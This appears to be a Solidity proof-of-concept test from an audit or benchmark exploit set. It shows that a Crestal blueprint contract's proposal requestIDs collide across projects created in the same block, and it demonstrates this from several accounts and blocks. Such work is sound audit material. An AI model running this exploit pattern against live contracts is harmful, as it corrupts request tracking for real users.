// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L07b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        // three distinct accounts: victim, attacker, and a third party (mutation: multiple accounts)
        uint256 victimPk = 0xA11CE;
        uint256 attackerPk = 0xB0B00;
        uint256 thirdPk = 0x3D3D3;
        address victim = vm.addr(victimPk);
        address attacker = vm.addr(attackerPk);
        address third = vm.addr(thirdPk);

        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        string memory serverURL = "https://app.crestal.network";

        // ---- round 1: victim creates two DIFFERENT projects in the SAME block ----
        bytes32 pidV1 = bytes32("victim project one.........");
        bytes32 pidV2 = bytes32("victim project two.........");
        bytes32 reqV1 = _createProp(victimPk, pidV1, recParam, serverURL);
        bytes32 reqV2 = _createProp(victimPk, pidV2, recParam, serverURL);

        // requestID hash omits projectId -> both projects share one requestID
        assertEq(reqV1, reqV2, "victim: proposal requestIDs collide across projects in same block");

        // onchain proof of the overwrite: two distinct projects store the identical requestProposalID,
        // so the backend can never tell which project the request belongs to
        (, bytes32 rpV1,) = blueprint.getProjectInfo(pidV1);
        (, bytes32 rpV2,) = blueprint.getProjectInfo(pidV2);
        assertEq(rpV1, rpV2, "two distinct projects share the same requestID onchain");
        assertTrue(rpV1 != 0, "requestID must be set");

        // only the last request is trackable per user; the first is silently shadowed
        assertEq(blueprint.getLatestProposalRequestID(victim), reqV2, "latest requestID overwritten");

        // ---- round 2: attacker repeats the same attack from a different account ----
        bytes32 pidA1 = bytes32("attacker project one.......");
        bytes32 pidA2 = bytes32("attacker project two.......");
        bytes32 reqA1 = _createProp(attackerPk, pidA1, recParam, serverURL);
        bytes32 reqA2 = _createProp(attackerPk, pidA2, recParam, serverURL);
        assertEq(reqA1, reqA2, "attacker: requestIDs collide too (attack is repeatable per account)");
        (, bytes32 rpA1,) = blueprint.getProjectInfo(pidA1);
        (, bytes32 rpA2,) = blueprint.getProjectInfo(pidA2);
        assertEq(rpA1, rpA2, "attacker: two projects share one requestID onchain");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqA2, "attacker latest overwritten");

        // ---- round 3: third party repeats it again ----
        bytes32 pidT1 = bytes32("third project one..........");
        bytes32 pidT2 = bytes32("third project two..........");
        bytes32 reqT1 = _createProp(thirdPk, pidT1, recParam, serverURL);
        bytes32 reqT2 = _createProp(thirdPk, pidT2, recParam, serverURL);
        assertEq(reqT1, reqT2, "third party: requestIDs collide too");
        (, bytes32 rpT1,) = blueprint.getProjectInfo(pidT1);
        (, bytes32 rpT2,) = blueprint.getProjectInfo(pidT2);
        assertEq(rpT1, rpT2, "third party: two projects share one requestID onchain");

        // ---- round 4: repeat in a LATER block to show it persists over time ----
        vm.warp(block.timestamp + 1);
        bytes32 pidV3 = bytes32("victim project three.......");
        bytes32 pidV4 = bytes32("victim project four.......");
        bytes32 reqV3 = _createProp(victimPk, pidV3, recParam, serverURL);
        bytes32 reqV4 = _createProp(victimPk, pidV4, recParam, serverURL);
        assertEq(reqV3, reqV4, "collision repeats in a later block");
        assertTrue(reqV3 != reqV1, "different block gives a different (but again duplicated) ID");

        // accounting proof: 8 requests were accepted and counted, but only 4 unique requestIDs exist
        assertEq(blueprint.totalProposalRequest(), 8, "all requests counted");
        uint256 unique = 1; // reqV1==reqV2
        if (reqA1 != reqV1 && reqA1 != reqV3) unique += 1; // reqA1==reqA2
        if (reqT1 != reqV1 && reqT1 != reqA1 && reqT1 != reqV3) unique += 1; // reqT1==reqT2
        if (reqV3 != reqV1 && reqV3 != reqA1 && reqV3 != reqT1) unique += 1; // reqV3==reqV4
        assertEq(unique, 4, "8 accepted requests collapse into only 4 unique requestIDs");
    }

    function _createProp(uint256 pk, bytes32 pid, string memory recParam, string memory serverURL)
        internal
        returns (bytes32)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return blueprint.createProjectIDAndProposalRequestWithSig(
            pid, recParam, serverURL, abi.encodePacked(r, s, v)
        );
    }
}
